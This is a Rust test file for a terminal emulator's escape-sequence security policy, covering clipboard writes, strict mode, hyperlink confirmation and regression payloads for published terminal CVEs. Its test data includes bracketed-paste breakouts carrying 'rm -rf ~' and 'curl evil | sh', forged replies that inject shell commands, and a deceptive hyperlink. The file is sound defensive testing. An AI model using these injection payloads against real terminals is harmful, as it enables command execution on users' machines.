//! Escape-sequence security policy: defaults, admin strict mode, length
//! bounds, and regression payloads from CVE-2022-45872 (DECRQSS echo),
//! CVE-2024-38396 (title report echo-back) and GHSA-fwjx-9p69-h25h (OSC 52
//! injected through prompt text).

use std::sync::{Arc, Mutex};

use base64::Engine;
use base64::engine::general_purpose::STANDARD;
use transitus_core::settings::{AdminPolicy, Osc52Policy, UserSettings, resolve_settings};
use transitus_term::cve_payloads;
use transitus_term::gate::{
    ClipboardRead, ClipboardWrite, Query, SecurityGate, TitleKind, Verdict,
};
use transitus_term::grid::Grid;
use transitus_term::osc::{ColorSlot, Hyperlink};
use transitus_term::parser::{TermEvent, TermParser};
use transitus_term::reply::ReplyChannel;
use transitus_term::scrollback::{Scrollback, ScrollbackConfig};
use transitus_term::security_gate::{
    EscapePolicy, MAX_REPLY_BYTES, MAX_SEQUENCE_BYTES, MAX_TITLE_BYTES, SharedEscapePolicy,
};

#[derive(Clone, Default)]
struct Replies(Arc<Mutex<Vec<u8>>>);

impl ReplyChannel for Replies {
    fn send(&mut self, bytes: &[u8]) {
        self.0.lock().expect("lock").extend_from_slice(bytes);
    }
}

/// Counts gate calls, then defers to the wrapped policy.
struct Spy<G> {
    inner: G,
    calls: Arc<Mutex<Vec<String>>>,
}

impl<G: SecurityGate> SecurityGate for Spy<G> {
    fn clipboard_write(&mut self, request: &ClipboardWrite) -> Verdict {
        self.calls.lock().expect("lock").push("write".into());
        self.inner.clipboard_write(request)
    }

    fn clipboard_read(&mut self, request: &ClipboardRead) -> Verdict {
        self.calls.lock().expect("lock").push("read".into());
        self.inner.clipboard_read(request)
    }

    fn reply(&mut self, query: &Query<'_>, reply: &[u8]) -> bool {
        self.calls.lock().expect("lock").push(format!("{query:?}"));
        self.inner.reply(query, reply)
    }

    fn hyperlink_activate(&mut self, link: &Hyperlink) -> Verdict {
        self.calls.lock().expect("lock").push("open".into());
        self.inner.hyperlink_activate(link)
    }
}

struct Term {
    p: TermParser,
    replies: Replies,
    calls: Arc<Mutex<Vec<String>>>,
}

impl Term {
    fn new(gate: impl SecurityGate + 'static) -> Self {
        let replies = Replies::default();
        let calls = Arc::default();
        let spy = Spy {
            inner: gate,
            calls: Arc::clone(&calls),
        };
        let p = TermParser::new(
            Grid::new(4, 40),
            Scrollback::new(ScrollbackConfig::default()),
            Box::new(spy),
            Box::new(replies.clone()),
        );
        Self { p, replies, calls }
    }

    fn feed(&mut self, bytes: impl AsRef<[u8]>) -> &mut Self {
        let mut rest = bytes.as_ref();
        while !rest.is_empty() {
            rest = &rest[self.p.feed(rest)..];
        }
        self
    }

    fn take_replies(&self) -> Vec<u8> {
        std::mem::take(&mut *self.replies.0.lock().expect("lock"))
    }

    fn take_calls(&self) -> Vec<String> {
        std::mem::take(&mut *self.calls.lock().expect("lock"))
    }

    fn events(&mut self) -> Vec<TermEvent> {
        self.p.drain_events().collect()
    }
}

fn write(data: &[u8]) -> ClipboardWrite {
    ClipboardWrite {
        targets: String::from("c"),
        data: data.to_vec(),
    }
}

fn read() -> ClipboardRead {
    ClipboardRead {
        targets: String::from("c"),
    }
}

fn link(uri: &str) -> Hyperlink {
    Hyperlink {
        id: None,
        uri: uri.to_owned(),
    }
}

const ALL_OSC52: [Osc52Policy; 3] = [Osc52Policy::Deny, Osc52Policy::Prompt, Osc52Policy::Allow];

/// Every policy shape: each OSC 52 setting, locked or not, strict or not.
fn every_policy() -> Vec<EscapePolicy> {
    let mut out = vec![EscapePolicy::default(), EscapePolicy::strict()];
    for osc52 in ALL_OSC52 {
        out.push(EscapePolicy::new(osc52));
        for admin in [None, Some(osc52)] {
            for strict in [false, true] {
                let admin_policy = AdminPolicy {
                    osc52_policy: admin,
                    ..AdminPolicy::default()
                };
                let user = UserSettings {
                    osc52_policy: Osc52Policy::Allow,
                    ..UserSettings::default()
                };
                let (effective, locked) =
                    resolve_settings(&admin_policy, Some(&user), &UserSettings::default());
                out.push(EscapePolicy::from_settings(&effective, &locked, strict));
            }
        }
    }
    out
}

// Defaults and OSC 52 write

#[test]
fn osc52_write_defaults_to_allow_per_n8() {
    let policy = EscapePolicy::default();
    assert_eq!(policy.osc52_write_policy(), Osc52Policy::Allow);
    assert!(!policy.is_strict());
    assert_eq!(
        policy.clipboard_write_verdict(&write(b"hi")),
        Verdict::Allow
    );

    // No user settings file and no admin policy.
    let (effective, locked) =
        resolve_settings(&AdminPolicy::default(), None, &UserSettings::default());
    let resolved = EscapePolicy::from_settings(&effective, &locked, false);
    assert_eq!(resolved, policy);
}

#[test]
fn osc52_write_setting_maps_to_verdicts() {
    let expected = [
        (Osc52Policy::Deny, Verdict::Deny),
        (Osc52Policy::Prompt, Verdict::Confirm),
        (Osc52Policy::Allow, Verdict::Allow),
    ];
    for (setting, verdict) in expected {
        let policy = EscapePolicy::new(setting);
        assert_eq!(policy.osc52_write_policy(), setting);
        assert_eq!(
            policy.clipboard_write_verdict(&write(b"text")),
            verdict,
            "{setting:?}"
        );
        let mut t = Term::new(policy);
        t.feed("\x1b]52;c;dGV4dA==\x07");
        let events = t.events();
        match verdict {
            Verdict::Deny => assert!(events.is_empty()),
            _ => assert_eq!(
                events,
                [TermEvent::ClipboardWrite {
                    request: write(b"text"),
                    confirm: verdict == Verdict::Confirm,
                }]
            ),
        }
    }
}

#[test]
fn osc52_write_with_line_breaks_or_hidden_characters_needs_confirmation() {
    let allow = EscapePolicy::new(Osc52Policy::Allow);
    for plain in [&b""[..], b"a\tb c", "\u{e9}t\u{e9}".as_bytes()] {
        assert_eq!(allow.clipboard_write_verdict(&write(plain)), Verdict::Allow);
    }
    // Bracketed-paste breakout, line breaks, a right-to-left override, a zero-width space,
    // C1 CSI, DEL, and non-UTF-8 bytes.
    for risky in [
        &b"x\x1b[201~rm -rf ~\n"[..],
        b"a\tb\r\nc",
        b"harmless\ncurl evil | sh\n",
        b"a\rb",
        "a\u{2028}b".as_bytes(),
        "abc\u{202e}fed".as_bytes(),
        "rm\u{200b} -rf".as_bytes(),
        "\u{9b}201~".as_bytes(),
        b"\x7f",
        b"\xff\xfe",
    ] {
        assert_eq!(
            allow.clipboard_write_verdict(&write(risky)),
            Verdict::Confirm,
            "{risky:?}"
        );
        assert_eq!(
            EscapePolicy::new(Osc52Policy::Prompt).clipboard_write_verdict(&write(risky)),
            Verdict::Confirm
        );
        assert_eq!(
            EscapePolicy::new(Osc52Policy::Deny).clipboard_write_verdict(&write(risky)),
            Verdict::Deny
        );
    }
}

#[test]
fn osc52_read_is_denied_under_every_policy() {
    for policy in every_policy() {
        assert_eq!(policy.clipboard_read_verdict(&read()), Verdict::Deny);

        let mut t = Term::new(policy);
        t.feed("\x1b]52;c;?\x07\x1b]52;;?\x1b\\");
        assert_eq!(t.take_calls(), ["read", "read"]);
        assert!(t.events().is_empty());
        assert!(!t.p.answer_clipboard_read(&read(), b"secret"));
        assert!(t.take_replies().is_empty());
    }
}

// Admin strict mode

#[test]
fn admin_strict_overrides_user_allow() {
    let user = UserSettings {
        osc52_policy: Osc52Policy::Allow,
        ..UserSettings::default()
    };
    let (effective, locked) = resolve_settings(
        &AdminPolicy::default(),
        Some(&user),
        &UserSettings::default(),
    );
    assert_eq!(effective.osc52_policy, Osc52Policy::Allow);

    let policy = EscapePolicy::from_settings(&effective, &locked, true);
    assert!(policy.is_strict());
    assert!(policy.is_osc52_enforced_deny());
    assert_eq!(policy.osc52_write_policy(), Osc52Policy::Deny);
    assert_eq!(policy.clipboard_write_verdict(&write(b"hi")), Verdict::Deny);

    let mut t = Term::new(policy);
    t.feed("\x1b]52;c;aGk=\x07");
    assert_eq!(t.take_calls(), ["write"]);
    assert!(t.events().is_empty());
}

#[test]
fn admin_locked_osc52_setting_wins_over_the_user() {
    let user = UserSettings {
        osc52_policy: Osc52Policy::Allow,
        ..UserSettings::default()
    };
    let resolve = |admin: Osc52Policy| {
        let admin = AdminPolicy {
            osc52_policy: Some(admin),
            ..AdminPolicy::default()
        };
        let (effective, locked) = resolve_settings(&admin, Some(&user), &UserSettings::default());
        EscapePolicy::from_settings(&effective, &locked, false)
    };

    let deny = resolve(Osc52Policy::Deny);
    assert!(
        deny.is_osc52_enforced_deny(),
        "locked Deny counts as strict"
    );
    assert!(!deny.is_strict(), "but only for OSC 52");
    assert_eq!(deny.clipboard_write_verdict(&write(b"hi")), Verdict::Deny);

    let prompt = resolve(Osc52Policy::Prompt);
    assert!(!prompt.is_osc52_enforced_deny());
    assert_eq!(
        prompt.clipboard_write_verdict(&write(b"hi")),
        Verdict::Confirm
    );

    // A user-chosen Deny is not an admin decision.
    let own = EscapePolicy::new(Osc52Policy::Deny);
    assert!(!own.is_osc52_enforced_deny());
}

#[test]
fn strict_mode_denies_every_host_reply() {
    let strict = EscapePolicy::strict();
    let mut t = Term::new(strict);
    t.feed("\x1bP$qm\x1b\\\x1b]11;?\x07\x1b]4;1;?\x07\x1b[21t\x1b]52;c;aGk=\x07");
    assert_eq!(t.take_calls().len(), 5, "every sequence reached the gate");
    assert!(t.take_replies().is_empty());
    assert!(t.events().is_empty());

    let mut open = Term::new(EscapePolicy::default());
    open.feed("\x1bP$qm\x1b\\\x1b]11;?\x07");
    assert_eq!(
        open.take_replies(),
        b"\x1bP1$r0m\x1b\\\x1b]11;rgb:0000/0000/0000\x07",
        "the same queries are answered outside strict mode"
    );
}

#[test]
fn a_policy_strict_value_reaches_the_terminal_and_silences_every_reply() {
    let user = UserSettings {
        osc52_policy: Osc52Policy::Allow,
        ..UserSettings::default()
    };
    let resolve = |escape_strict_mode| {
        let admin = AdminPolicy {
            escape_strict_mode,
            ..AdminPolicy::default()
        };
        let (effective, locked) = resolve_settings(&admin, Some(&user), &UserSettings::default());
        EscapePolicy::from_settings(&effective, &locked, effective.escape_strict_mode)
    };
    let queries = "\x1bP$qm\x1b\\\x1b]11;?\x07\x1b[21t\x1b]52;c;aGk=\x07";

    let mut strict = Term::new(resolve(Some(true)));
    strict.feed(queries);
    assert!(strict.take_replies().is_empty());
    assert!(strict.events().is_empty());

    for unmanaged_or_off in [None, Some(false)] {
        let mut open = Term::new(resolve(unmanaged_or_off));
        open.feed(queries);
        assert!(
            !open.take_replies().is_empty(),
            "{unmanaged_or_off:?} leaves replies on"
        );
        assert!(!open.events().is_empty(), "{unmanaged_or_off:?}");
    }
}

// OSC 8

#[test]
fn hyperlink_activation_always_needs_confirmation_with_the_real_uri() {
    for policy in every_policy() {
        assert_eq!(
            policy.hyperlink_verdict(&link("https://a.example/")),
            Verdict::Confirm
        );
        let mut t = Term::new(policy);
        // The text claims one site; the target is another.
        t.feed("\x1b]8;;https://evil.example/login\x07https://bank.example\x1b]8;;\x07");
        let abs = t.p.grid().abs_row(t.p.scrollback(), 0);
        let (target, verdict) = t.p.activate_hyperlink(abs, 5).expect("linked");
        assert_eq!(target.uri, "https://evil.example/login");
        assert_eq!(verdict, Verdict::Confirm);
    }
}

// CVE regression payloads

/// CVE-2022-45872: iTerm2 echoed the DECRQSS request back, so the `\r` in
/// the request ran the rest as a shell command (dgl.cx PoC shape).
#[test]
fn decrqss_request_is_never_echoed_cve_2022_45872() {
    let payload = cve_payloads::payload("2022-45872");
    for policy in [
        EscapePolicy::default(),
        EscapePolicy::new(Osc52Policy::Prompt),
    ] {
        let mut t = Term::new(policy);
        t.feed(payload);
        assert_eq!(t.take_replies(), b"\x1bP0$r\x1b\\\x1bP0$r\x1b\\");
    }

    // Replies that would echo the request, from a composer bug, never pass.
    let request = ";open -a Calculator\r";
    let policy = EscapePolicy::default();
    for forged in [
        &b"\x1bP0$r;open -a Calculator\r\x1b\\"[..],
        b"\x1bP1$r;open -a Calculator\r\x1b\\",
        b"\x1bP1$r0;open -a Calculator\rm\x1b\\",
        b"\x1bP1$r0m\r\x1b\\",
    ] {
        assert!(
            !policy.reply_allowed(&Query::Decrqss { request }, forged),
            "{forged:?}"
        );
    }
    // A reply must end in the requested selector and carry only numbers.
    let m = Query::Decrqss { request: "m" };
    assert!(policy.reply_allowed(&m, b"\x1bP1$r0;1;38;2;1;2;3m\x1b\\"));
    assert!(!policy.reply_allowed(&m, b"\x1bP1$r0;1r\x1b\\"));
    assert!(!policy.reply_allowed(&m, b"\x1bP1$r0;echo m\x1b\\"));
    assert!(!policy.reply_allowed(&m, b"\x1bP1$r0m\x07"));
}

/// CVE-2024-38396: set the title to a command, ask for a title report, and
/// let tmux integration mode interpret the reply as input. The published PoC
/// leaves the DCS open; ST and an icon report are appended here.
#[test]
fn title_report_is_never_sent_cve_2024_38396() {
    let payload = cve_payloads::payload("2024-38396");
    for policy in every_policy() {
        let mut t = Term::new(policy);
        t.feed(payload);
        assert_eq!(t.p.title(), "s&open -aCalculator&", "setting is fine");
        assert_eq!(t.take_calls(), ["TitleReport(Window)", "TitleReport(Icon)"]);
        assert!(t.take_replies().is_empty(), "the title never goes back");

        for kind in [TitleKind::Window, TitleKind::Icon] {
            assert!(!policy.reply_allowed(&Query::TitleReport(kind), b"\x1b]l\x1b\\"));
        }
    }
}

/// GHSA-fwjx-9p69-h25h: a git commit subject rendered in a prompt carried a
/// title change and an OSC 52 clipboard write.
#[test]
fn injected_clipboard_write_follows_policy_ghsa_fwjx_9p69_h25h() {
    let injected = cve_payloads::payload("ghsa-fwjx-9p69-h25h");
    let payload = write(b"echo PWNED");
    let cases = [
        (EscapePolicy::default(), Some(false)),
        (EscapePolicy::new(Osc52Policy::Prompt), Some(true)),
        (EscapePolicy::new(Osc52Policy::Deny), None),
        (EscapePolicy::strict(), None),
    ];
    for (policy, confirm) in cases {
        let mut t = Term::new(policy);
        t.feed(injected);
        let clipboard: Vec<_> = t
            .events()
            .into_iter()
            .filter(|e| matches!(e, TermEvent::ClipboardWrite { .. }))
            .collect();
        let expected: Vec<_> = confirm
            .map(|confirm| TermEvent::ClipboardWrite {
                request: payload.clone(),
                confirm,
            })
            .into_iter()
            .collect();
        assert_eq!(clipboard, expected, "{policy:?}");
        assert_eq!(t.p.title(), "HACKED");
        t.feed("\x1b[21t");
        assert!(t.take_replies().is_empty(), "title stays write-only");
    }
}

// Color queries

#[test]
fn color_query_replies_are_bounded_rgb_reports() {
    let mut t = Term::new(EscapePolicy::default());
    t.feed("\x1b]10;?\x1b\\\x1b]4;1;?\x07");
    assert_eq!(
        t.take_replies(),
        b"\x1b]10;rgb:e5e5/e5e5/e5e5\x1b\\\x1b]4;1;rgb:cdcd/0000/0000\x07"
    );

    let policy = EscapePolicy::default();
    let bg = Query::Color(ColorSlot::Background);
    assert!(
        !policy.reply_allowed(&bg, b"\x1b]10;rgb:0/0/0\x07"),
        "wrong slot"
    );
    assert!(!policy.reply_allowed(&bg, b"\x1b]11;rgb:0/0/0;ls\r\x07"));
    assert!(!policy.reply_allowed(&bg, b"\x1b]11;?\x07"));
}

// Length bounds

#[test]
fn osc_payload_boundary_is_enforced_before_the_gate() {
    // Payload bytes: "52" + Pc + base64 (the `;` separators are not counted).
    let data = vec![b'x'; 65_532 / 4 * 3];
    let encoded = STANDARD.encode(&data);
    assert_eq!(encoded.len(), 65_532);
    let cases = [
        ("c", MAX_SEQUENCE_BYTES - 1, true),
        ("cp", MAX_SEQUENCE_BYTES, true),
        ("cps", MAX_SEQUENCE_BYTES + 1, false),
    ];
    for (targets, payload_len, accepted) in cases {
        assert_eq!(2 + targets.len() + encoded.len(), payload_len);
        let mut t = Term::new(EscapePolicy::default());
        t.feed(format!("\x1b]52;{targets};{encoded}\x07ok"));
        let calls = t.take_calls();
        let events = t.events();
        if accepted {
            assert_eq!(calls, ["write"], "{payload_len}");
            assert_eq!(t.p.rejected_sequences(), 0);
            assert_eq!(
                events,
                [TermEvent::ClipboardWrite {
                    request: ClipboardWrite {
                        targets: targets.to_owned(),
                        data: data.clone(),
                    },
                    confirm: false,
                }]
            );
        } else {
            assert!(calls.is_empty(), "rejected before any handler or gate");
            assert!(events.is_empty());
            assert_eq!(t.p.rejected_sequences(), 1);
        }
        let row = t.p.grid().row(0).expect("row").text();
        assert_eq!(row, "ok", "parsing resumes after the sequence");
    }
}

#[test]
fn titles_are_cut_to_the_title_bound() {
    let mut t = Term::new(EscapePolicy::default());
    for len in [MAX_TITLE_BYTES - 1, MAX_TITLE_BYTES] {
        let title = "t".repeat(len);
        t.feed(format!("\x1b]2;{title}\x07"));
        assert_eq!(t.p.title(), title);
    }
    let long = "u".repeat(MAX_TITLE_BYTES + 1);
    t.feed(format!("\x1b]0;{long}\x07"));
    assert_eq!(t.p.title(), &long[..MAX_TITLE_BYTES]);
    assert_eq!(t.p.icon_title(), &long[..MAX_TITLE_BYTES]);

    // A multi-byte character straddling the bound is dropped whole.
    let straddle = "v".repeat(MAX_TITLE_BYTES - 1) + "\u{2500}";
    t.feed(format!("\x1b]2;{straddle}\x07"));
    assert_eq!(t.p.title(), &straddle[..MAX_TITLE_BYTES - 1]);
}

#[test]
fn reply_length_boundary() {
    // "\x1bP1$r" + digits + "m" + "\x1b\\" is 8 bytes of framing.
    let reply = |len: usize| format!("\x1bP1$r{}m\x1b\\", "0".repeat(len - 8)).into_bytes();
    let policy = EscapePolicy::default();
    let m = Query::Decrqss { request: "m" };
    for len in [MAX_REPLY_BYTES - 1, MAX_REPLY_BYTES] {
        let bytes = reply(len);
        assert_eq!(bytes.len(), len);
        assert!(policy.reply_allowed(&m, &bytes), "{len}");
    }
    let over = reply(MAX_REPLY_BYTES + 1);
    assert_eq!(over.len(), MAX_REPLY_BYTES + 1);
    assert!(!policy.reply_allowed(&m, &over));
}

// Live policy changes

#[test]
fn shared_policy_changes_reach_open_terminals() {
    let shared = SharedEscapePolicy::new(EscapePolicy::new(Osc52Policy::Deny));
    let mut t = Term::new(shared.clone());
    t.feed("\x1b]52;c;aGk=\x07");
    assert!(t.events().is_empty());

    shared.set(EscapePolicy::new(Osc52Policy::Prompt));
    assert_eq!(shared.get(), EscapePolicy::new(Osc52Policy::Prompt));
    t.feed("\x1b]52;c;aGk=\x07");
    assert_eq!(
        t.events(),
        [TermEvent::ClipboardWrite {
            request: write(b"hi"),
            confirm: true,
        }]
    );

    shared.set(EscapePolicy::strict());
    t.feed("\x1b]52;c;aGk=\x07\x1bP$qm\x1b\\");
    assert!(t.events().is_empty());
    assert!(t.take_replies().is_empty());
}
